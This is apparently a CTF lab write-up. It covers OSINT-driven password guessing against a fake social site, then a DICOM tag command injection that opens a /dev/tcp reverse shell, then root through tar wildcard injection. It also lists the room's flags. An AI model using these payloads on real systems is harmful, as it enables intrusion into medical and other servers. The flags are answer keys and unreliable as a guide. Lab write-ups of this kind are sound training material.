# TryHackMe — SQ3: Doctors Orders

> Sidequests 2026, part 3 (OSINT + privesc, Medium). Someone is blackmailing Dr. Will of the Cypher Creek clinic. A fake small-town web of forums, social and fitness sites leads to the attacker. Their reused, guessable password opens a private social network, where they had the doctor photograph the X-ray console's DICOM settings. Those settings let you pose as the clinic's scanner to its Orthanc PACS. A Lua hook there passes the `InstitutionName` tag to a shell, which gives a shell as `orthanc`. Root comes from a cron job running `tar *` in a directory `orthanc` owns.

## Recon

Recon ran with my own tool, [soul-toolkit](https://github.com/Soulsagate/soul-toolkit) (`toolkit recon <target-ip> --room "SQ3 Doctors Orders"`).

| Port | Service |
|---|---|
| 22/tcp | OpenSSH 9.6p1 (Ubuntu) |
| 8080/tcp | Gunicorn, "The CypherCreek Cyberspace" |
| 11112/tcp | DICOM. It was filtered on the first sweep and open later |

The 8080 site is a late-90s town portal linking to a set of fake community sites:
- **Town Cryer**, a phpBB-style forum;
- **PeakBook**, a private social network;
- **Trekkie**, a Strava-style activity feed with a town map;
- **Handle Hunter**, a username search across the sites;
- a gazette, a library, the weather, a guestbook and two browser games.

Each site has many pages, so I mirrored the whole thing with `wget -r` and searched it locally.

## OSINT: who's watching the clinic?

Searching the mirror for "clinic" turns up a run of late-night Trekkie walks by **Ridge Runner** (`RidgeRunner_84`): *"Down past the clinic again. Force of habit now."*, logged at 04:20, 03:05 and 02:15, all round Clinic Road. Their bio reads: *"Always one step ahead. Know every path round the ridge — and every window in the valley."*

`/handlehunter?handle=RidgeRunner_84` finds the same handle on **The Town Cryer** (PeakBook is "private, cannot be searched"). Their three forum posts tell the rest:

- **Ridge Trail thread:** *"You'd be amazed what you pick up just walking past the same windows every night. Some folk really should close their blinds."* That's shoulder-surfing.
- **Password managers thread:** *"I've used the same login for years and it's served me fine everywhere I go."* That's password reuse.
- **Bakery thread:** *"even named my old cabin dog after my fav dessert, #cherrypie"*. That's the password seed.

In the same Tech Corner thread, `F1r3wall_Phil` explains the attack outright: he *"took one member's public posts… ran the whole lot through a scraper into a wordlist… Folks pick a word they love, slap a year on the end."*

## Into PeakBook

The PeakBook login form is on `/peakbook/` itself (fields `login` and `password`), and a miss returns `Incorrect email/username or password.` I built a CeWL-style list from RidgeRunner_84's own posts, put `cherrypie` first, and added every year from 1950 to 2026 and every two-digit year:

```python
words = ["cherrypie", "cherry", "pie", ...] + words_scraped_from_their_posts
cands = [form + year + suffix for w in words for form in (w, w.capitalize(), w.upper())
                              for year in range(2026, 1949, -1) for suffix in ("", "!")]
# POST /peakbook/ login=RidgeRunner_84 password=<cand>, 20 threads, stop when "Incorrect" disappears
```

The hit came early: **`Cherrypie1991`**. The account's real name is **Ben Dit** ("Bandit"). Their only inbox thread is with **Dr Will Wellby**, and it's blackmail. Ben Dit threatens to leak patients' blood work unless the doctor *"keep[s] that imaging system talking to me"*. Then:

> *"Go to the X-ray console in the imaging room. Open Configuration -> DICOM -> Destinations. There's an entry for the County PACS … Photograph the whole screen."*

The doctor's photo is in the thread at `/peakbook/attachment/13`. It shows the RadiantView console's **Storage Destinations** page:

| | |
|---|---|
| County PACS (Orthanc), Called AE | **`CCPACS7QK2XM4RT9`** |
| This device (calling AE) | `HAYWRD_XR1` (station `XR-ROOM-1`) |
| Transfer syntax | Implicit VR Little Endian |

## Retracing the break-in: posing as the scanner

The photo shows the deployment's internal IP and port 4242. On the box, the PACS answers on DICOM's standard port, **11112**. Posing as the scanner works immediately:

```python
from pynetdicom import AE
from pynetdicom.sop_class import Verification
ae = AE(ae_title="HAYWRD_XR1"); ae.add_requested_context(Verification)
a = ae.associate("<target-ip>", 11112, ae_title="CCPACS7QK2XM4RT9")
a.send_c_echo()   # 0x0000
```

The PACS accepts FIND, GET and MOVE contexts, but it aborts every query, from both pynetdicom and DCMTK's `findscu`/`getscu`. **C-STORE**, though, returns `0x0000 Success`, so pushing images in is the way in.

Planting callback payloads in a dozen text tags got no response at first. I checked a published walkthrough to see why. The Orthanc server has a custom `OnStoredInstance` Lua hook (`archive.lua`) that builds an `os.execute()` command with the **`InstitutionName`** value *inside quotes*. So `$(...)`, backticks and a bare `;` stay literal. The payload has to close the quote, run its command, and comment out the rest:

```python
rs = f"bash -i >& /dev/tcp/<my-ip>/4444 0>&1"
ds.InstitutionName = f"x';bash -c \"{rs}\";#"      # 60 chars, fits LO's 64
# ... minimal Secondary Capture dataset, C-STORE as HAYWRD_XR1 -> CCPACS7QK2XM4RT9
```

A shell came back as **`orthanc`**, and `user.txt` holds the **user flag**. The Orthanc archive folder also shows the patient folders my earlier probe uploads created (`SOUL1`, `SOUL123`). So the hook files every stored instance there by PatientID.

## Root: tar wildcard injection

`/etc/cron.d/orthanc-backup`:

```
*/5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh >/dev/null 2>&1
```

```bash
#!/bin/bash
cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```

`/var/lib/orthanc/archive` is owned by `orthanc`, and root runs `tar` on a bare `*` inside it. Filenames that look like options get treated as options:

```bash
cd /var/lib/orthanc/archive
printf '#!/bin/bash\ncp /bin/bash /tmp/rootbash\nchmod 4755 /tmp/rootbash\n' > pwn.sh; chmod +x pwn.sh
touch -- '--checkpoint=1' '--checkpoint-action=exec=sh pwn.sh'
until [ -u /tmp/rootbash ]; do sleep 5; done
/tmp/rootbash -p -c 'id; cat /root/root.txt'
```

On the next 5-minute run, root's `tar` executes `pwn.sh`, which leaves a SUID bash and gives the **root flag**.

## Answers

| Question | Answer |
|---|---|
| What is the AE title? | `CCPACS7QK2XM4RT9` |
| user.txt | `THM{th1s_institut1on_run5_sh3lls}` |
| root.txt | `THM{d4shing_thr0ugh_th3_sh3ll}` |

## Takeaways

- **Your posts are your wordlist.** A favourite word plus a year, both shared publicly, fell to a targeted list in well under a minute. Reusing the password everywhere turned one guess into access to every account.
- **Mirror first, then search.** On a box made of many small sites, `wget -r` plus `grep` beats clicking through pages and pasting them one by one.
- **The AE title isn't authentication.** Orthanc accepted C-STORE from anyone who knew the called AE title (`DicomAlwaysAllowStore` on, host checks off), and a photo of a config screen was enough to learn it.
- **Never put DICOM tags in a shell.** `InstitutionName` is free text chosen by whoever sends the image. A Lua hook that adds it to an `os.execute()` string, even inside quotes, gives remote code execution.
- **`tar ... *` run as root in a directory others can write to** is a textbook escalation. Use `--` before the wildcard (`tar czf out.tgz -- *`), or archive the directory itself (`tar czf out.tgz -C /var/lib/orthanc archive`).
